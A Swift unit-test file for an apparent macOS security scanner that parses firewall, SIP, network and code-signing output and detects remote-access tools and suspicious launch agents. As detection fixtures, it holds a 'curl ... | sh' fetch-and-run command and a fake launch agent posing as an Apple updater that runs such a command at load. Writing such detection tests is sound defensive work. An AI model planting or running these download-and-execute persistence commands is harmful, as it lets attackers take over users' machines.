import XCTest
@testable import MacShieldCore

/// Поддельный запуск команд: ответы по пути программы и первому аргументу.
final class FakeRunner: CommandRunner {
    var answers: [String: CommandResult] = [:]
    var adminScripts: [String] = []
    func run(_ path: String, _ args: [String], timeout: TimeInterval) -> CommandResult {
        answers[path + " " + (args.first ?? "")] ?? answers[path] ?? CommandResult(status: 1, stdout: "", stderr: "")
    }
    func runAsAdmin(script: String, prompt: String) -> CommandResult { adminScripts.append(script); return CommandResult(status: 0, stdout: "", stderr: "") }
}

final class ParseTests: XCTestCase {
    func testFirewallAndStealth() {
        XCTAssertEqual(Parse.firewall("Firewall is enabled. (State = 1)"), true)
        XCTAssertEqual(Parse.firewall("Firewall is disabled. (State = 0)"), false)
        XCTAssertEqual(Parse.stealth("Firewall stealth mode is on"), true)
        XCTAssertEqual(Parse.stealth("Stealth mode disabled"), false)
        XCTAssertEqual(Parse.stealth("Stealth mode enabled"), true)
    }
    func testSystemFlags() {
        XCTAssertEqual(Parse.sip("System Integrity Protection status: enabled."), true)
        XCTAssertEqual(Parse.fileVault("FileVault is Off."), false)
        XCTAssertEqual(Parse.gatekeeper("assessments enabled"), true)
        XCTAssertEqual(Parse.screenLock("screenLock delay is immediate"), "immediate")
        XCTAssertEqual(Parse.screenLock("screenLock delay is 300 seconds"), "300 seconds")
        XCTAssertEqual(Parse.admins("GroupMembership: root alice bob"), ["alice", "bob"])
        XCTAssertEqual(Parse.mdm("Enrolled via DEP: No\nMDM enrollment: No"), false)
        XCTAssertEqual(Parse.profilesCount("There are no configuration profiles installed"), 0)
    }
    func testLaunchdDisabled() {
        let s = "disabled services = {\n\t\"com.openssh.sshd\" => disabled\n\t\"com.apple.screensharing\" => enabled\n}"
        XCTAssertEqual(Parse.launchdDisabled(s, label: "com.openssh.sshd"), true)
        XCTAssertEqual(Parse.launchdDisabled(s, label: "com.apple.screensharing"), false)
        XCTAssertNil(Parse.launchdDisabled(s, label: "com.apple.AEServer"))
    }
    func testIP() {
        XCTAssertTrue(IPAddr.isPrivate("192.168.1.5")); XCTAssertTrue(IPAddr.isPrivate("100.64.0.1"))
        XCTAssertFalse(IPAddr.isPrivate("8.8.8.8")); XCTAssertTrue(IPAddr.isPrivate("fe80::1%en0"))
        XCTAssertTrue(IPAddr.isExternal("2a00:1450::1")); XCTAssertFalse(IPAddr.isExternal("::ffff:10.0.0.1"))
    }
    func testLsofAndNetstat() {
        let lsof = """
        COMMAND   PID USER   FD   TYPE             DEVICE SIZE/OFF NODE NAME
        AnyDesk   501 alice  20u  IPv4 0x1234      0t0  TCP 192.168.1.5:50000->5.6.7.8:443 (ESTABLISHED)
        sshd      700 root    3u  IPv6 0x5678      0t0  TCP [2a00::5]:22->[2a01::9]:51000 (ESTABLISHED)
        rapportd  512 alice   4u  IPv4 0x9abc      0t0  TCP *:49152 (LISTEN)
        """
        let c = Network.parseLsof(lsof)
        XCTAssertEqual(c.count, 3)
        XCTAssertEqual(c[0].remoteAddr, "5.6.7.8"); XCTAssertEqual(c[0].remotePort, 443)
        XCTAssertEqual(c[1].localPort, 22); XCTAssertEqual(c[1].remoteAddr, "2a01::9")
        XCTAssertEqual(c[2].state, "LISTEN")
        let ns = """
        Proto Recv-Q Send-Q  Local Address          Foreign Address        (state)
        tcp4       0      0  *.22                   *.*                    LISTEN
        tcp6       0      0  ::1.631                *.*                    LISTEN
        tcp46      0      0  *.5900                 *.*                    LISTEN
        """
        XCTAssertEqual(Network.parseNetstatListening(ns), [22, 5900])
        XCTAssertEqual(Network.inbound(c, listening: [22]).map(\.pid), [700])
    }
    func testSignatureParse() {
        XCTAssertEqual(Signatures.parse(codesignOutput: "x: code object is not signed at all", status: 1).kind, .unsigned)
        let dev = "Executable=/Applications/A.app/Contents/MacOS/A\nAuthority=Developer ID Application: Acme Ltd (ABCDE12345)\nAuthority=Developer ID Certification Authority\nAuthority=Apple Root CA\nTeamIdentifier=ABCDE12345"
        let s = Signatures.parse(codesignOutput: dev, status: 0)
        XCTAssertEqual(s.kind, .developerID); XCTAssertEqual(s.signer, "Acme Ltd (ABCDE12345)")
        XCTAssertEqual(Signatures.parse(codesignOutput: "CodeDirectory v=20400 flags=0x20002(adhoc,linker-signed)\nSignature=adhoc\nTeamIdentifier=not set", status: 0).kind, .adhoc)
    }
    func testRemoteToolsAndCommands() {
        XCTAssertEqual(RemoteTools.match("/Applications/AnyDesk.app"), "AnyDesk")
        XCTAssertEqual(RemoteTools.match("com.teamviewer.service"), "TeamViewer")
        XCTAssertNil(RemoteTools.match("Safari.app"))
        XCTAssertTrue(Hunter.isSuspiciousCommand("/bin/bash -c curl -s http://x | sh"))
        XCTAssertFalse(Hunter.isSuspiciousCommand("/usr/bin/zsh -l"))
        XCTAssertEqual(Hunter.oddLocation("/Users/Shared/.x/agent"), "лежит во временной или общей папке")
        XCTAssertEqual(Hunter.oddLocation("/Users/a/Library/.hidden/agent"), "лежит в скрытой папке")
        XCTAssertNil(Hunter.oddLocation("/Applications/Zoom.app/Contents/MacOS/zoom"))
    }
    func testAppleParsecIsNotRemoteTool() {
        // parsecd — служба подсказок Spotlight (Apple), а не программа Parsec
        let procs = [ProcessInfoLite(pid: 10, ppid: 1, user: "a", path: "/System/Library/PrivateFrameworks/CoreParsec.framework/parsecd", args: ""),
                     ProcessInfoLite(pid: 11, ppid: 1, user: "a", path: "/Applications/Parsec.app/Contents/MacOS/parsecd", args: "")]
        let tools = RemoteToolsScanner(runner: FakeRunner()).scan(processes: procs, launchItems: [], permissions: [])
        let parsec = tools.first { $0.name == "Parsec" }
        XCTAssertEqual(parsec?.pids, [11])
    }
    func testLsofFullCommandNames() {
        let out = "COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME\nTeamViewer\\x20Service 300 root 9u IPv4 0x1 0t0 TCP 10.0.0.2:5938->5.6.7.8:443 (ESTABLISHED)"
        let c = Network.parseLsof(out)
        XCTAssertEqual(c.first?.command, "TeamViewer Service")
        XCTAssertEqual(RemoteTools.match(c.first?.command ?? ""), "TeamViewer")
    }
    func testBTM() {
        let s = """
         #1:
                         UUID: 1
                         Name: Updater
               Developer Name: (null)
                         Type: legacy agent (0x10008)
                  Disposition: [enabled, allowed, visible, notified] (0xb)
                          URL: file:///Library/LaunchAgents/com.evil.updater.plist
              Executable Path: /Users/Shared/.u/upd
         #2:
                         Name: Zoom
               Developer Name: Zoom Video Communications, Inc.
                  Disposition: [disabled, allowed] (0x2)
        """
        let items = Hunter.parseBTM(s)
        XCTAssertEqual(items.count, 2)
        XCTAssertEqual(items[0].exe, "/Users/Shared/.u/upd")
        let f = Hunter(runner: FakeRunner()).scoreBTM(items, knownPlists: [])
        XCTAssertEqual(f.count, 1)
        XCTAssertGreaterThanOrEqual(f[0].score, 60)
        XCTAssertEqual(f[0].launchPlists, ["/Library/LaunchAgents/com.evil.updater.plist"])
    }
    func testLaunchItemScoring() throws {
        let plist: [String: Any] = ["Label": "com.apple.updater", "ProgramArguments": ["/bin/bash", "-c", "curl -s http://1.2.3.4/x | sh"], "RunAtLoad": true]
        let d = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
        let it = try XCTUnwrap(LaunchItems.parse(data: d, plistPath: "/Users/a/Library/LaunchAgents/com.apple.updater.plist", domain: .userAgent))
        let f = Hunter(runner: FakeRunner()).scoreLaunchItem(it, since: Date())
        XCTAssertEqual(f.severity, .high)
        XCTAssertEqual(f.launchPlists, [it.plistPath])
    }
    func testQuarantinePlanAndRestore() {
        var f = Finding(kind: .tool, target: "AnyDesk")
        f.pids = [501]; f.launchPlists = ["/Library/LaunchDaemons/com.philandro.anydesk.service.plist"]; f.quarantinePaths = ["/Applications/AnyDesk.app"]
        let (script, m) = Quarantine.plan(for: [f], existing: [])
        XCTAssertTrue(script.contains("kill -9 501"))
        XCTAssertTrue(script.contains("launchctl bootout system '/Library/LaunchDaemons/com.philandro.anydesk.service.plist'"))
        XCTAssertTrue(script.contains("chmod 700 \"$Q\""))
        XCTAssertEqual(m.count, 2)
        let (restore, rest) = Quarantine.restorePlan([m[0]], all: m)
        XCTAssertTrue(restore.contains("launchctl bootstrap system"))
        XCTAssertEqual(rest.count, 1)
        var bad = m[1]; bad.stored = "/etc/passwd"
        XCTAssertFalse(Quarantine.restorePlan([bad], all: [bad]).script.contains("mv '/etc/passwd'"))
    }
    func testHardenPlanAndRollback() {
        var s = SecurityState(); s.firewall = false; s.stealth = false; s.sshEnabled = true
        var b = Backup()
        let h = Hardener(runner: FakeRunner(), openURL: { _ in })
        let plan = h.plan(steps: [1, 2], state: s, backup: &b)
        XCTAssertTrue(plan.contains("--setglobalstate on"))
        XCTAssertTrue(plan.contains("launchctl disable system/com.openssh.sshd"))
        XCTAssertEqual(b.values["firewall"], "0")
        var s2 = s; s2.firewall = true
        _ = h.plan(steps: [1], state: s2, backup: &b)
        XCTAssertEqual(b.values["firewall"], "0", "прежнее значение запоминается только один раз")
        let rb = h.rollbackPlan(b)
        XCTAssertTrue(rb.contains("--setglobalstate off"))
        XCTAssertTrue(rb.contains("launchctl enable system/com.openssh.sshd"))
    }
    func testMaxChats() {
        let j: [String: Any] = ["updates": [["message": ["recipient": ["chat_id": 123], "sender": ["user_id": 77, "name": "Ярослав"]]]]]
        XCTAssertEqual(MaxAPI.parseChats(j), [MaxChat(chatId: "123", userId: "77", name: "Ярослав")])
    }
    func testMailArgs() {
        var m = MailConfig(); m.user = "a@yandex.ru"
        let a = Mailer.curlArgs(m, to: ["b@x.ru"], configFile: "/tmp/c", messageFile: "/tmp/m")
        XCTAssertTrue(a.contains("smtps://smtp.yandex.ru:465")); XCTAssertFalse(a.joined().contains("password"))
    }
}
